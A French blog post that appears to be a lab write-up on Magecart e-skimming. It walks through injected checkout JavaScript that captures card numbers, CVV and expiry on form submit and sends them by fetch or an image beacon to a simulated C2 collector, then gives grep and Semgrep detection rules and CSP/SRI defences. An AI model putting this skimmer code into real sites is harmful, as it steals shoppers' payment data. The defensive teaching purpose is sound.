---
title: "Comprendre Magecart : comment les attaques d'e-skimming volent les données de paiement"
slug: "understanding-magecart"
date: 2026-02-05
description: "Une analyse approfondie du Lab 1 : comment les attaques Magecart de base compromettent les sites d'e-commerce pour voler des données de cartes bancaires, et comment les détecter et les prévenir."
categories: ["threat-intel"]
tags: ["magecart", "e-skimming", "javascript", "payment-security", "lab-writeup", "pci-dss"]
author: "PCI Oasis"
ShowToc: true
TocOpen: true
---

> **À des fins pédagogiques uniquement.** Cet article et le Lab 1 ont une vocation strictement pédagogique. Les exemples de code illustrent des techniques d'attaque afin d'aider les professionnels de la sécurité à les comprendre et à s'en protéger. N'utilisez jamais ces techniques sur des systèmes qui ne vous appartiennent pas.

## Qu'est-ce que Magecart ?

**Magecart** n'est pas un groupe de pirates unique, mais un terme générique qui désigne plusieurs organisations cybercriminelles spécialisées dans le vol de données de cartes de paiement sur les sites d'e-commerce. Ces attaques sont également appelées :

- **E-skimming** : version numérique des skimmers physiques de cartes
- **Web skimming** : écrémage de données sur des pages web
- **Formjacking** : détournement des soumissions de formulaires
- **Digital skimming** : terme générique pour le vol de cartes en ligne

Le nom vient des premières attaques visant des paniers d'achat basés sur **Magento**, mais les techniques ont évolué pour cibler tout site web qui traite des informations de paiement : Shopify, WooCommerce, plateformes d'e-commerce sur mesure, etc.

## Impact réel et violations notables

Les attaques Magecart ont causé d'importants dommages financiers et d'image dans le monde entier. Le Lab 1 simule des techniques proches de celles employées lors de ces violations réelles :

| Incident | Impact |
|---|---|
| British Airways (2018) | 380 000 clients touchés ; amende RGPD de 20 M£ |
| Ticketmaster (2018) | 40 000 victimes |
| Newegg (2018) | Attaque persistante pendant 1 mois chez un grand distributeur d'électronique |
| Macy's (2019) | Vol de données de paiement des clients |
| Forbes Magazine (2019) | Page d'abonnement compromise |

Plus de **70 000 sites web** ont été compromis par des groupes Magecart depuis 2015.

## Anatomie de l'attaque

Les attaques Magecart classiques suivent un schéma constant, que le Lab 1 reproduit dans un environnement contrôlé.

### Étape 1 : compromission initiale

Les attaquants obtiennent un accès leur permettant d'injecter du JavaScript malveillant par :

- Des identifiants d'administration compromis (mots de passe faibles, hameçonnage)
- L'exploitation de vulnérabilités du CMS (Magento, plugins WooCommerce)
- Des attaques sur la chaîne d'approvisionnement (compromission de scripts tiers)
- Des attaques côté serveur (injection SQL, RCE)

### Étape 2 : injection de code

L'attaque consiste à **ajouter du code malveillant** à la fin de fichiers JavaScript légitimes. Dans le Lab 1, cela est illustré dans `checkout-compromised.js` :

```javascript
// ============================================================
// LEGITIMATE CHECKOUT CODE (lines 1-239)
// ============================================================
;(function () {
  'use strict'
  // Normal checkout validation, UI updates, etc.
})()

// ============================================================
// MALICIOUS CODE INJECTED BY ATTACKERS (lines 240+)
// In real attacks: heavily obfuscated, minified, hidden
// ============================================================
;(function () {
  setTimeout(function () {
    // Skimmer initialization with delay to avoid detection
  }, 500)
})()
```

> **Pourquoi deux blocs IIFE ?** L'utilisation d'expressions de fonction invoquées immédiatement (IIFE) distinctes garantit que le code malveillant s'exécute de façon indépendante sans casser le fonctionnement légitime du paiement. Les clients finalisent leurs achats normalement pendant que leurs données sont volées en silence.

### Étape 3 : interception du formulaire

Le skimmer attend la soumission du formulaire de paiement et capture tous les champs sensibles :

```javascript
form.addEventListener('submit', function (event) {
  const cardData = extractCardData()

  if (hasValidCardData(cardData)) {
    setTimeout(() => exfiltrateData(cardData), CONFIG.delay)
  }

  // CRITICAL: Allow legitimate checkout to continue
  // (No preventDefault() — victim doesn't notice anything wrong)
})
```

### Étape 4 : extraction des données

Le skimmer interroge méthodiquement les champs de paiement en utilisant plusieurs stratégies de sélecteurs :

```javascript
function extractCardData() {
  return {
    cardNumber: getFieldValue(['#card-number', '[name="cardNumber"]']),
    cvv:        getFieldValue(['#cvv', '[name="cvv"]']),
    expiry:     getFieldValue(['#expiry', '[name="expiry"]']),
    cardholderName:  getFieldValue(['#cardholder-name', '[name="cardholderName"]']),
    billingAddress:  getFieldValue(['#billing-address', '[name="billingAddress"]']),
    city:  getFieldValue(['#city', '[name="city"]']),
    zip:   getFieldValue(['#zip', '[name="zip"]']),
    email: getFieldValue(['#email', '[name="email"]']),
    metadata: {
      url:       window.location.href,
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent
    }
  }
}
```

### Étape 5 : exfiltration des données

Les données volées sont envoyées vers un serveur C2 contrôlé par l'attaquant, avec un repli fetch/beacon :

```javascript
function exfiltrateData(data) {
  // Primary: AJAX POST
  fetch(CONFIG.exfilUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(data),
    mode: 'cors',
    credentials: 'omit'  // avoid sending cookies
  })
  .catch(() => {
    // Fallback: image beacon if fetch is blocked
    const img = new Image()
    img.src = CONFIG.exfilUrl + '?d=' + btoa(JSON.stringify(data))
  })
}
```

## Le serveur C2 (commande et contrôle)

Le Lab 1 comprend un serveur C2 d'attaquant simulé qui montre comment les données volées sont collectées. Les véritables attaquants hébergent leur infrastructure C2 sur :

- Des serveurs légitimes compromis (pour éviter d'éveiller les soupçons)
- Des hébergeurs « bulletproof » (résistants aux demandes de retrait)
- Des domaines imitant des services légitimes (par ex. `google-analytics-cdn.com`)

Le serveur C2 du Lab 1 reçoit et journalise les données de cartes volées :

```javascript
app.post('/collect', async (req, res) => {
  const stolenData = req.body

  // Validate if card data is "sellable"
  const validation = validateCardData(stolenData)

  // Log to file (attackers use encrypted databases)
  await logStolenData(stolenData)

  // Return success to avoid alerting the skimmer
  res.status(200).json({ status: 'ok' })
})
```

**Ce que les attaquants font des données volées :**
- Les vendre sur des places de marché du dark web, de 5 à 30 $ par carte
- Les utiliser pour des achats frauduleux de biens de grande valeur
- Les agréger avec d'autres données pour constituer des identités complètes
- Les transmettre à des mules financières pour encaisser les fonds via des intermédiaires

## Présentation technique du Lab 1

### Structure des fichiers

```
01-basic-magecart/
├── vulnerable-site/              # Target e-commerce website
│   ├── index.html                # Store homepage
│   ├── checkout.html             # Checkout page
│   └── js/
│       ├── checkout.js           # Original legitimate code
│       └── checkout-compromised.js  # Legitimate + skimmer
├── malicious-code/
│   └── c2-server/
│       ├── server.js             # Data collection server
│       └── dashboard.html        # Stolen data viewer
└── test/                         # Playwright test suite
```

### Principales signatures de détection

Le Lab 1 vous apprend à repérer ces indicateurs essentiels :

**1. Motif à double IIFE**

Deux IIFE distinctes dans le même fichier, en particulier lorsqu'un `setTimeout` enveloppe le second bloc, constituent un fort indicateur de code injecté.

**2. Objets CONFIG contenant des URL externes**

```javascript
const CONFIG = {
  exfilUrl: '/lab1/c2/collect',  // external endpoint!
  delay: 100,
  debug: true
}
```

**3. Écouteurs d'événements de formulaire qui n'appellent pas `preventDefault()`**

Les gestionnaires de formulaires légitimes empêchent généralement la soumission par défaut. Les skimmers la laissent explicitement se produire pour éviter d'être détectés.

**4. Requêtes réseau vers des domaines sans lien avec le paiement**

Des requêtes POST émises pendant le paiement vers des domaines autres que celui de votre prestataire de paiement sont très suspectes.

## Méthodes de détection

### Outils de développement du navigateur (DevTools)

Ouvrez les DevTools (F12) et vérifiez :

1. **Onglet Network** : filtrez sur « collect » ou « beacon » ; recherchez des requêtes POST vers des domaines inattendus
2. **Onglet Sources** : ouvrez `checkout*.js` et recherchez `exfilUrl`, `CONFIG`, `extractCardData`
3. **Onglet Console** : activez « Preserve log » et recherchez les messages de journal `[SKIMMER]`

### Analyse statique

```bash
# Exfiltration URLs
grep -r "exfilUrl\|c2Server\|collectUrl" --include="*.js" .

# Form event listeners
grep -r "addEventListener.*submit" --include="*.js" .

# Data extraction patterns
grep -r "cardNumber\|cvv.*expiry" --include="*.js" .

# Fetch/beacon patterns
grep -r "fetch.*POST\|new Image.*src" --include="*.js" .
```

### Règle Semgrep

```yaml
rules:
  - id: credit-card-exfiltration
    patterns:
      - pattern: fetch($URL, { ... body: $DATA ... })
      - metavariable-regex:
          metavariable: $DATA
          regex: '.*(card|cvv|expir).*'
    message: "Potential credit card data exfiltration"
    severity: ERROR
```

## Stratégies de prévention

### Politique de sécurité du contenu (CSP)

La CSP est l'une des défenses les plus efficaces. Restreignez les sources de scripts et les points de terminaison de connexion :

```http
Content-Security-Policy:
  script-src 'self' https://trusted-cdn.com;
  connect-src 'self' https://api.payment-provider.com;
  form-action 'self';
  frame-ancestors 'none';
  report-uri /csp-violation-report;
```

### Subresource Integrity (SRI)

Assurez-vous que les scripts chargés n'ont pas été altérés :

```html
<script src="checkout.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uyk..."
        crossorigin="anonymous"></script>
```

### Défenses complémentaires

- **Surveillance de l'intégrité des fichiers (FIM)** : détecter les modifications non autorisées des fichiers JavaScript
- **Audits de sécurité réguliers** : examiner les scripts et dépendances tiers
- **Authentification multifacteur** : protéger les comptes d'administration contre la compromission
- **Surveillance réseau** : alerter en cas de connexions sortantes inattendues pendant le paiement
- **Iframes de paiement** : isoler les formulaires de paiement du contexte JavaScript de votre domaine

## Points clés à retenir

- Les attaques Magecart injectent du JavaScript pour voler silencieusement les données de paiement
- Les skimmers laissent le paiement légitime se poursuivre, ce qui masque le vol
- Les scripts tiers constituent un vecteur d'attaque majeur
- Les politiques CSP peuvent bloquer efficacement les requêtes réseau non autorisées
- L'audit régulier des scripts et les empreintes SRI assurent une défense en profondeur

## Essayez par vous-même

Prêt à voir ces techniques en action ? Le [Lab 1](https://labs.pcioasis.com/lab1) offre un environnement sûr et contrôlé pour :

- Explorer le JavaScript compromis et le comparer à l'original légitime
- Observer l'exfiltration des données en direct dans les DevTools du navigateur
- Consulter le tableau de bord C2 de l'attaquant avec les données capturées
- Vous exercer à la détection avec les méthodes décrites ci-dessus
- Exécuter les tests Playwright automatisés pour vérifier le comportement du skimmer

**Poursuivez votre apprentissage :**
- [Lab 2 : skimming basé sur le DOM](https://labs.pcioasis.com/lab2) : manipulation avancée du DOM et surveillance des champs en temps réel
- [Lab 3 : détournement d'extensions de navigateur](https://labs.pcioasis.com/lab3) : abus d'API privilégiées et attaques par extension
- [Matrice MITRE ATT&CK](https://labs.pcioasis.com/mitre-attack) : rattacher les techniques d'e-skimming au référentiel
- [Modèle de menace interactif](https://labs.pcioasis.com/threat-model) : visualiser les vecteurs d'attaque

---

*Nous participons au [Google Summer of Code](https://github.com/pci-tamper-protect/e-skimming-labs/blob/stg/docs/GOOGLE_SUMMER_OF_CODE_IDEAS.md). Aidez-nous à créer de nouveaux labs d'attaque, des outils de détection ou des moteurs de détection fondés sur le ML.*
